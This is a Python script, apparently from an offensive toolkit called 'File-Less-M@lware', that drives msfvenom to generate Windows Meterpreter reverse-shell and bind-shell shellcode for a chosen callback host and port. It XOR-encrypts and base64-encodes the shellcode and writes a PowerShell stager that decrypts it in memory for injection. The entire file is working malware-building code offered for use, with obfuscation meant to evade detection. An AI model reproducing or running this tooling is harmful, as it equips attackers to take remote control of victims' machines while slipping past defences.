#!/usr/bin/env python3
"""
File-Less-M@lware Payload Generator
Generates shellcode and encrypts it for the fileless loader
# Signed: skynetfc
"""

import os
import sys
import base64
import argparse
import subprocess
import tempfile
from typing import List, Tuple

# XOR encryption key (16 bytes)
ENCRYPTION_KEY = bytes([0x41, 0x5E, 0x3F, 0x2A, 0x77, 0x8B, 0x9C, 0xD1,
                        0xE2, 0x0F, 0x4C, 0x66, 0x33, 0x19, 0xAA, 0xBD])

def check_msfvenom() -> bool:
    """Check if msfvenom is available"""
    try:
        subprocess.run(['msfvenom', '--version'], capture_output=True, check=True)
        return True
    except (subprocess.CalledProcessError, FileNotFoundError):
        return False

def generate_shellcode(lhost: str, lport: int, payload_type: str = 'reverse_https', 
                       architecture: str = 'x64') -> bytes:
    """Generate shellcode using msfvenom"""
    arch_map = {'x64': 'x64', 'x86': 'x86'}
    payload_map = {
        'reverse_tcp': f'windows/{arch_map[architecture]}/meterpreter/reverse_tcp',
        'reverse_https': f'windows/{arch_map[architecture]}/meterpreter/reverse_https',
        'reverse_http': f'windows/{arch_map[architecture]}/meterpreter/reverse_http',
        'bind_tcp': f'windows/{arch_map[architecture]}/meterpreter/bind_tcp',
    }
    
    if payload_type not in payload_map:
        print(f"[!] Unknown payload type: {payload_type}")
        print(f"[!] Available: {', '.join(payload_map.keys())}")
        sys.exit(1)
    
    msf_payload = payload_map[payload_type]
    print(f"[*] Generating {msf_payload} LHOST={lhost} LPORT={lport}")
    
    cmd = [
        'msfvenom',
        '-p', msf_payload,
        f'LHOST={lhost}',
        f'LPORT={lport}',
        '-f', 'raw',
        '-o', '-'
    ]
    
    result = subprocess.run(cmd, capture_output=True)
    if result.returncode != 0:
        print(f"[!] msfvenom failed: {result.stderr.decode()}")
        sys.exit(1)
    
    return result.stdout

def generate_custom_shellcode_from_file(filepath: str) -> bytes:
    """Load raw shellcode from a binary file"""
    with open(filepath, 'rb') as f:
        return f.read()

def xor_encrypt(data: bytes, key: bytes = ENCRYPTION_KEY) -> bytes:
    """XOR encrypt data with rolling key"""
    result = bytearray(len(data))
    for i in range(len(data)):
        result[i] = data[i] ^ key[i % len(key)]
    return bytes(result)

def encrypt_shellcode(shellcode: bytes) -> Tuple[str, str]:
    """
    Encrypt shellcode and return both the encrypted bytes and a C# byte array
    Returns: (base64_encoded, csharp_array_string)
    """
    encrypted = xor_encrypt(shellcode)
    b64_encoded = base64.b64encode(encrypted).decode()
    
    # Also generate C# style array for those who prefer it
    cs_array = "new byte[] { " + ", ".join(f"0x{b:02x}" for b in encrypted) + " }"
    
    return b64_encoded, cs_array

def generate_powershell_array(shellcode: bytes) -> str:
    """Generate PowerShell byte array from raw shellcode"""
    lines = []
    for i in range(0, len(shellcode), 12):
        chunk = shellcode[i:i+12]
        hex_bytes = ", ".join(f"0x{b:02x}" for b in chunk)
        lines.append(f"    {hex_bytes},")
    return "\n".join(lines)

def create_stager(base64_encrypted: str) -> str:
    """Generate the complete PowerShell loader stager"""
    return f'''# File-Less-M@lware - Fileless Payload Stager
# Generated: {__import__('datetime').datetime.now().isoformat()}

# XOR Decryption Key
$encKey = @({', '.join(f'0x{b:02x}' for b in ENCRYPTION_KEY)})

# Encrypted shellcode (base64)
$encryptedB64 = "{base64_encrypted}"

# Decode and decrypt in memory
$encryptedBytes = [Convert]::FromBase64String($encryptedB64)
$decrypted = New-Object Byte[] $encryptedBytes.Length
for($i=0; $i -lt $encryptedBytes.Length; $i++) {{
    $decrypted[$i] = $encryptedBytes[$i] -bxor $encKey[$i % $encKey.Length]
}}

Write-Host "[+] Shellcode decrypted ({{$($decrypted.Length)}} bytes)"
Write-Host "[+] Ready for injection..."
'''

def generate_payload(lhost: str, lport: int, payload_type: str = 'reverse_https',
                     architecture: str = 'x64', shellcode_file: str = None,
                     output_dir: str = 'generated'):
    """Main payload generation routine"""
    
    print("""
    ╔══════════════════════════════════════════╗
    ║   File-Less-M@lware Payload Generator    ║
    ║    Advanced File-Less-M@lware Framework  ║
    ╚══════════════════════════════════════════╝
    """)
    
    os.makedirs(output_dir, exist_ok=True)
    
    # Generate or load shellcode
    if shellcode_file:
        print(f"[*] Loading shellcode from: {shellcode_file}")
        shellcode = generate_custom_shellcode_from_file(shellcode_file)
    elif check_msfvenom():
        print("[*] Using msfvenom for shellcode generation")
        shellcode = generate_shellcode(lhost, lport, payload_type, architecture)
    else:
        print("[!] msfvenom not found. Provide a raw shellcode file with --shellcode")
        sys.exit(1)
    
    print(f"[+] Shellcode size: {len(shellcode)} bytes")
    
    # Encrypt shellcode
    b64_encrypted, cs_array = encrypt_shellcode(shellcode)
    
    # Generate stager
    stager = create_stager(b64_encrypted)
    
    # Save artifacts
    raw_output = os.path.join(output_dir, 'shellcode.raw')
    with open(raw_output, 'wb') as f:
        f.write(shellcode)
    print(f"[+] Saved raw shellcode: {raw_output}")
    
    encrypted_output = os.path.join(output_dir, 'shellcode.enc')
    with open(encrypted_output, 'wb') as f:
        f.write(base64.b64decode(b64_encrypted))
    print(f"[+] Saved encrypted shellcode: {encrypted_output}")
    
    stager_output = os.path.join(output_dir, 'stager.ps1')
    with open(stager_output, 'w') as f:
        f.write(stager)
    print(f"[+] Saved loader stager: {stager_output}")
    
    # Print summary
    print(f"""
    ╔══════════════════════════════════════════╗
    ║           GENERATION COMPLETE            ║
    ╠══════════════════════════════════════════╣
    ║  Payload  : {payload_type:<29} ║
    ║  LHOST    : {lhost:<29} ║
    ║  LPORT    : {lport:<29} ║
    ║  Arch     : {architecture:<29} ║
    ║  Size     : {len(shellcode):<8} bytes       {'' if len(shellcode) < 1000 else ''}  ║
    ║  Encrypted: {b64_encrypted[:40]}...        ║
    ╚══════════════════════════════════════════╝
    """)
    
    return stager

if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='File-Less-M@lware Payload Generator')
    parser.add_argument('--lhost', required=True, help='Callback IP address')
    parser.add_argument('--lport', type=int, default=443, help='Callback port')
    parser.add_argument('--payload', default='reverse_https',
                        choices=['reverse_tcp', 'reverse_https', 'reverse_http', 'bind_tcp'],
                        help='Payload type')
    parser.add_argument('--arch', default='x64', choices=['x64', 'x86'], help='Architecture')
    parser.add_argument('--shellcode', help='Raw shellcode file (bypasses msfvenom)')
    parser.add_argument('--output', default='generated', help='Output directory')
    
    args = parser.parse_args()
    generate_payload(args.lhost, args.lport, args.payload, args.arch, args.shellcode, args.output)

# ============================================================
# File-Less-M@lware - Advanced File-Less-M@lware Framework
# Signed: skynetfc
# ============================================================
